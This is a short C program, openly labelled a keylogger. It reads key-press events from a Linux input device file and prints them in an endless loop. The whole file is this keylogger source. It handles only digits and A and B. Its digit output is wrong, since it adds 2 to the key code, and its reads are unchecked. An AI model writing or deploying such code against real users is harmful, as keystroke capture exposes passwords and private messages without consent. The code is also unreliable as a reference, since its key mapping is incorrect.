#include<stdio.h>
#include<fcntl.h>
#include<stdlib.h>
#include<linux/input.h>
#include<unistd.h>


int main(int argc, char *argv[]){
        if(argc != 2){
                printf("Usage: %s <event-file>\n ", argv[0]);
                exit(-1);
        }
        printf("Keylogger running ....\n");
        int fd= open(argv[1], O_RDONLY, 0);
        struct input_event ie;
        char key[100];
        while(1){
                read(fd, &ie, sizeof(ie));
                if(ie.type != EV_KEY) continue;
                if(ie.value != 1) continue;
                if( ie.code >= 2 && ie.code <= 10){
                 printf(" %d\n", ie.code + 2);
                }else if(ie.code == 11){
                 printf("0");
                }else if(ie.code == KEY_A){
                 printf("A");
                }else if(ie.code == KEY_B){
                 printf("B");
                }else{
                printf("unknow key pressed. code:: %d\n", ie.code);
                }
                fflush(stdout);
        };
}
